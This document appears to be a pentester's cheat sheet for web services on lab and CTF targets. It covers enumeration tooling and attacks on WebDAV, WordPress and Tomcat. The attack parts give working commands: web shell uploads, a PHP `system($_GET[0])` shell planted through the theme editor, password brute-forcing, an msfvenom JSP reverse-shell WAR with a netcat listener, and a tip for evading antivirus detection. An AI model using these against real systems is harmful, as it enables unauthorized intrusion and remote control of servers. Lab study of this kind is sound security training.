
#### 80 HTTP

**Key Actions**


### Techstack Enumeration**
```
whatweb
```
### Directory Enumeration

##### Feroxbuster

Default mode (by default uses the SecLists raft-medium-directories.txt wordlist)
```
feroxbuster -u http://192.168.1.4
```
-r flag to continue the directory brute forcing on the redirected URL
```
feroxbuster -u http://192.168.1.4 -r
```
-x flag for specific extensions
```
feroxbuster -u http://192.168.1.4 -x php,txt
```
 -C or –filter-status, to skip the results of the mentioned status codes.
```
feroxbuster -u http://192.168.1.4 -C 403,404
```
-w or –wordlist flag and then give the wordlist path
```
feroxbuster -u http://10.10.10.63 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html
```
To explicitly define the request header to be used, we can use the -H flag
```
feroxbuster -u http://10.10.11.243 -H 'Authorization: Basic YWRtaW46YWRtaW4='
```
–cookies or -b To use a specific cookie value in all the requests
```
feroxbuster -u http://192.168.1.4 --cookies PHPSESSID=t54ij15l5d51i2tc7j1k1tu4p4
```
-f or –add-slash flag to add a slash (/) after every request,
```
feroxbuster -u http://192.168.1.4 -f
```

##### Dirbuster
```
dirbuster -u https://streamio.htb -t 20 -l /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -e php -r dirscans/streamioscan

# Sometimes you should run on specfic dir, fir example I didnt got admin/master.php at first, but when ran on /admin I got it

dirbuster -u https://streamio.htb/admin -t 20 -l /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -e php -r dirscans/streamioscan

# you may use diff wordlist but the above one gives perfect results in most cases

# https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/raft-medium-files-lowercase.txt
# https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/directory-list-2.3-big.txt

```
```

# Try Other tools gobuster, dirbuster

gobuster -u http://10.10.93.218/ -w /usr/share/wordlists/dirbuster/directory-list-1.0.txt dir 

gobuster -u http://10.10.10.63:50000/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html



```

### Subdomain Enumeration

[subdomains-top1million-5000.txt](https://github.com/danielmiessler/SecLists/blob/master/Discovery/DNS/subdomains-top1million-5000.txt)
```
wfuzz -u http://10.10.11.177 -H "Host: FUZZ.siteisup.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --hh 1131

wfuzz -u http://10.10.11.187 -H "Host: FUZZ.flight.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --hw 530 

# --hh is chars and --hw is words
```
ffuf
```
ffuf -ic -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt  -u http://flight.htb -H 'HOST: FUZZ.flight.htb' -fs 7069

ffuf -c -r -w "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt" -u "http://FUZZ.flight.htb/"

# -fs is size ie words
```
Dnsenum
```
dnsenum --dnsserver 10.10.10.248 -f /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt -o scans/dnsenum-bitquark-intelligence.htb intelligence.htb dnsenum VERSION:1.2.6
```

**Discover more query Parameter**

Below was authenticate page hence need to provide cookie
```
wfuzz -u https://streamio.htb/admin/?FUZZ= -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -H "Cookie: PHPSESSID=jtde06u71uq4t7pvs59b8iis1o" --hh 1678
```

**get php code using filter**

I’ll use a PHP filter to get the source for master.php by visiting https://streamio.htb/admin/?debug=php://filter/convert.base64-encode/resource=master.php


**Downloading Git Repo**

python git-dumper

Note that you wont see all files in browser, you need to dump and analyse .git
```
# pip is a general-purpose package installer for both libraries and apps with no environment isolation. pipx is made specifically for application installation, as it adds isolation yet still makes the apps available in your shell

pipx install git-dumper
git-dumper https://example.com/.git ./dumped
```

gitdumper.sh

```
wget https://raw.githubusercontent.com/internetwache/GitTools/master/Dumper/gitdumper.sh
chmod +x gitdumper.sh

sudo bash./gitdumper http://website.com/.git ~/website
```

```
sudo bash ./gitdumper.sh https://helpdeskz.com/.git/ .              
```

### Curl and Wget

```
curl -O "https://example.com/filename.zip"
```
Download multiple files
```
curl -O "https://example.com/file1.zip" -O "https://example.com/file2.zip"
```
Save with a custom filename
```
curl -o customfile.zip "https://example.com/filename.zip"
```
Follow redirects: By default, curl does not follow HTTP redirects 
```
curl -L -O "http://example.com/redirect-link"
```


Wget
```
wget https://example.com/files/document.pdf
```
Download multiple files from a list:
```
wget -i urls.txt
```
Save with a different filename
```
wget -O custom_name.pdf https://example.com/files/document.pdf
```
Save to a specific directory
```
wget -P /path/to/downloads/ https://example.com/files/document.pdf
```



#### WebDav 
**ENUMERATION**
- Http methods supported by /webdav
    - `nmap -p 80 -sV 10.5.17.75 --script http-methods --script-args http-methods.url-path=/webdav/`
- Webdav scan
    - `nmap -p 80 -sV 10.5.17.75 --script http-webdav-scan --script-args http-methods.url-path=/webdav/`
- Checking files that can be uploaded
    - `davtest -auth bob:password_123321 -url http://10.5.27.32`

**EXPLOITATION**

- Connectiing to site
    - `curl http://192.245.191.3/webdav/ --user "admin:angels"` / `curl http://192.245.191.3/secure/ --user "admin:brittany"`
- Connecting Webdav
    - `davtest -auth admin:angels -url http://192.245.191.3/webdav/`
    
- Uploading files
    - `curl http://192.49.74.3/webdav/ --user "admin:angels" --upload-file /root/backdoor.asp`
- Downloading files

- Uploading/Downloading/Deleting files to /Webdav
    - `cadaver http://10.5.27.32/webdav`
        - `put /usr/share/webshells/asp/webshell.asp `
        - `delete webshell.asp`

- Uploading files using Metasploit
    - `use exploit/windows/iis/iis_webdav_upload_asp` > `set RHOSTS 10.5.26.116` > `set PATH /webdav/newshell.asp` > `set httpUsername bob` > `set httppassword password_123321` > `set LHOST 10.10.12.2` >  `set LPORT 1234` > `exploit`

#### Wordpress 

**ENUMERATION**

- /robots.txt
    -  `/robots.txt`- presence of the `/wp-admin` and `/wp-content` will confirm we are dealing with wordpress.`/wp-admin` Typically attempting to browse to the `wp-admin` directory will redirect us to the `wp-login.php`, `wp-content/plugins` This folder is helpful to enumerate vulnerable plugins. `wp-content/themes` These files should be carefully enumerated as they may lead to RCE.

- Inpect Source Code
    - grepping wordpress to confirm its wordpress 
        - `curl -s http://blog.inlanefreight.local | grep WordPress`
    - grepping themes on pages
        - `curl -s http://blog.inlanefreight.local/ | grep themes`
    - grepping plugins on pages
        - `curl -s http://blog.inlanefreight.local | grep plugins `

- Plugins and themes
    - `wpscan --url http://10.10.207.150/blog/ -e vp,u`

- Enumerating Users
    - Observing error on login page `/wp-login.php`. for invalid user and password
    - wpscan - `wpscan --url http://10.10.207.150/blog/ -e vp,u`

**ATTACKS**

- Themes with known vulnerabilities

- Plugins with known vulnerabilities

- Brute Force Login Page
    - `wpscan --url http://10.10.207.150/blog/ --usernames admin --passwords rockyou.txt --max-threads 50`
    - `sudo wpscan --password-attack xmlrpc -t 20 -U john -P /usr/share/wordlists/rockyou.txt --url http://blog.inlanefreight.local`

- Remote code execution via the theme editor.

- One Way
    - Click on Appearance on the side panel and select Theme Editor. Click on Select after selecting the theme, and we can edit an uncommon page such as `404.php `to add a web shell.
        - Add php Code: `system($_GET[0]);`
    - Click on Update File at the bottom to save. We know that WordPress themes are located at /wp-content/themes/<theme name>. We can interact with the web shell via the browser or using `cURL.`
        - `curl http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=id`




    - Enumerate Plugins and Users on wordpress
        - `wpscan --url http://10.10.207.150/blog/ -e vp,u`
    - Brute Force for any username (in this case admin)
        - `wpscan --url http://10.10.207.150/blog/ --usernames admin --passwords rockyou.txt --max-threads 50`

#### Tomcat

**Discovery/Footprinting**
    -  Server header in the HTTP response. 
    - 404, Requesting an invalid page should reveal the server and version.
    -  Another method of detecting a Tomcat server and version is through the /docs page. This is the default documentation page, which may not be removed by administrators. 
        - `curl -s http://app-dev.inlanefreight.local:8080/docs/ | grep Tomcat `

- General Folder Structure
```
├── bin
├── conf
│   ├── catalina.policy
│   ├── catalina.properties
│   ├── context.xml
│   ├── tomcat-users.xml
│   ├── tomcat-users.xsd
│   └── web.xml
├── lib
├── logs
├── temp
├── webapps
│   ├── manager
│   │   ├── images
│   │   ├── META-INF
│   │   └── WEB-INF
|   |       └── web.xml
│   └── ROOT
│       └── WEB-INF
└── work
    └── Catalina
        └── localhost
```
- The `bin` folder stores scripts and binaries needed to start and run a Tomcat server. 
- The `conf` folder stores various configuration files used by Tomcat. - The `tomcat-users.xml` file stores user credentials and their assigned roles. The tomcat-users.xml file is used to allow or disallow access to the `/manager` and `/host-manager` admin pages
- The `lib` folder holds the various JAR files needed for the correct functioning of Tomcat. 
- The `logs` and `temp` folders store temporary log files. 
- The `webapps` folder is the default webroot of Tomcat and hosts all the applications. 
- The `work` folder acts as a cache and is used to store data during runtime.

Each folder inside `webapps` is expected to have the following structure.
```
webapps/customapp
├── images
├── index.jsp
├── META-INF
│   └── context.xml
├── status.xsd
└── WEB-INF
    ├── jsp
    |   └── admin.jsp
    └── web.xml
    └── lib
    |    └── jdbc_drivers.jar
    └── classes
        └── AdminServlet.class  
```
- `WEB-INF/web.xml` - The most important file among these is WEB-INF/web.xml, which is known as the deployment descriptor. This file stores information about the routes used by the application and the classes handling these routes. The web.xml descriptor holds a lot of sensitive information and is an important file to check when leveraging a `Local File Inclusion (LFI) `
- `WEB-INF/classes` - All compiled classes used by the application should be stored in the WEB-INF/classes folder. These classes might contain important business logic as well as sensitive information. Any vulnerability in these files can lead to total compromise of the website. 
- The `lib` folder stores the libraries needed by that particular application.
- The `jsp` folder stores Jakarta Server Pages (JSP), formerly known as JavaServer Pages

Here’s an example `web.xml` file.

```
<?xml version="1.0" encoding="ISO-8859-1"?>

<!DOCTYPE web-app PUBLIC "-//Sun Microsystems, Inc.//DTD Web Application 2.3//EN" "http://java.sun.com/dtd/web-app_2_3.dtd">

<web-app>
  <servlet>
    <servlet-name>AdminServlet</servlet-name>
    <servlet-class>com.inlanefreight.api.AdminServlet</servlet-class>
  </servlet>

  <servlet-mapping>
    <servlet-name>AdminServlet</servlet-name>
    <url-pattern>/admin</url-pattern>
  </servlet-mapping>
</web-app> 
```
- The `web.xml` configuration above defines a new servlet named `AdminServlet` that is mapped to the class `com.inlanefreight.api.AdminServlet`. Java uses the dot notation to create package names, meaning the path on disk for the class defined above would be:
    - `classes/com/inlanefreight/api/AdminServlet.class`
- Next, a new servlet mapping is created to map requests to `/admin` with `AdminServlet`. This configuration will send any request received for /admin to the AdminServlet.class class for processing. 

**Enumeration** 

- After fingerprinting the Tomcat instance, unless it has a known vulnerability, we'll typically want to look for the `/manager and the /host-manager pages`. We can attempt to locate these with a tool such as `Gobuster` or just browse directly to them.
    - ` gobuster dir -u http://web01.inlanefreight.local:8180/ -w /usr/share/dirbuster/wordlists/directory-list-2.3-small.txt`

- We may be able to either log in to one of these using weak credentials such as `tomcat:tomcat, admin:admin, etc`. If these first few tries don't work, we can try a `password brute force attack against the login page`, 

- If we are successful in logging in, we can upload a Web Application Resource or Web Application ARchive (WAR) file containing a `JSP web shell `and obtain `remote code execution` on the Tomcat server.

**Attack**

- Tomcat Manager - Login Brute Force
    - As discussed in the previous section, if we can access the `/manager or /host-manager endpoints`, we can likely achieve `remote code execution` on the Tomcat server. 
    - Let's start by b`rute-forcing the Tomcat manager` page on the Tomcat instance. We can use the `auxiliary/scanner/http/tomcat_mgr_login` Metasploit module for these purposes, `Burp Suite Intruder` or `any number of scripts `to achieve this.
        - Let's say a particular Metasploit module (or another tool) is failing or not behaving the way we believe it should. We can always use Burp Suite or ZAP to proxy the traffic and troubleshoot. To do this, first, `fire up Burp Suite` and then set the PROXIES option like the following
            - msf6 auxiliary(scanner/http/tomcat_mgr_login) > `set PROXIES HTTP:127.0.0.1:8080`
    - We can also use Python script, This is a very straightforward script that takes a few arguments. We can run the script with -h to see what it requires to run
        - https://github.com/b33lz3bub-1/Tomcat-Manager-Bruteforce

- Tomcat Manager - WAR File Upload
    - A `WAR, or Web Application Archive`, is used to quickly deploy web applications and backup storage. Many Tomcat installations provide a GUI interface to manage the application. This interface is available at /manager/html by default, which only users assigned the manager-gui role are allowed to access. Valid manager credentials can be used to upload a packaged Tomcat application (.WAR file) and compromise the application.
    - After performing a brute force attack and answering questions 1 and 2 below, browse to http://web01.inlanefreight.local:8180/manager/html and enter the credentials.
    -  A WAR file can be created using the zip utility. A JSP web shell such as below can be downloaded and placed within the archive.
        - https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
    - Click on Browse to select the .war file and then click on Deploy.This file is uploaded to the manager GUI, after which the /backup application will be added to the table.
    - Browsing to http://web01.inlanefreight.local:8180/backup/cmd.jsp will present us with a web shell that we can use to run commands on the Tomcat server. From here, we could upgrade our web shell to an interactive reverse shell and continue. we can interact with this web shell via the browser or using cURL on the command line. Try both!
        -`curl http://web01.inlanefreight.local:8180/backup/cmd.jsp?cmd=id`
    - CleanUp - To clean up after ourselves, we can go back to the main Tomcat Manager page and click the Undeploy button next to the backups application after, of course, noting down the file and upload location for our report, which in our example is /opt/tomcat/apache-tomcat-10.0.10/webapps. If we do an ls on that directory from our web shell, we'll see the uploaded backup.war file and the backup directory containing the cmd.jsp script and META-INF created after the application deploys. Clicking on Undeploy will typically remove the uploaded WAR archive and the directory associated with the application.
    - Another Way
        - We could also use `msfvenom` to generate a malicious WAR file. The payload `java/jsp_shell_reverse_tcp` will execute a reverse shell through a JSP file. Browse to the Tomcat console and deploy this file. Tomcat automatically extracts the WAR file contents and deploys it.
            - `msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=4443 -f war > backup.war`
        - Start a `Netcat` listener and click on /backup to execute the shell.
            - `nc -lnvp 4443`
        - The `multi/http/tomcat_mgr_upload` Metasploit module can be used to automate the process shown above
    - Below mentioned JSP web shell is very lightweight (under 1kb) and utilizes a Bookmarklet or browser bookmark to execute the JavaScript needed for the functionality of the web shell and user interface. Without it, browsing to an uploaded cmd.jsp would render nothing. This is an excellent option to minimize our footprint and possibly evade detections for standard JSP web shells (though the JSP code may need to be modified a bit, change `FileOutputStream(f);stream.write(m);o="Uploaded`:
 to `FileOutputStream(f);stream.write(m);o="uPlOaDeD`:
).
        - https://github.com/SecurityRiskAdvisors/cmd.jsp
        - The web shell as is only gets detected by 2/58 anti-virus vendors.

#### Jenkins

##### Command Execution & Shell

Execution via Job - https://0xdf.gitlab.io/2022/04/14/htb-jeeves.html#execution-via-job-1

Execution via Script Console - https://0xdf.gitlab.io/2022/04/14/htb-jeeves.html#execution-via-script-console-2

Shell - https://0xdf.gitlab.io/2022/04/14/htb-jeeves.html#shell
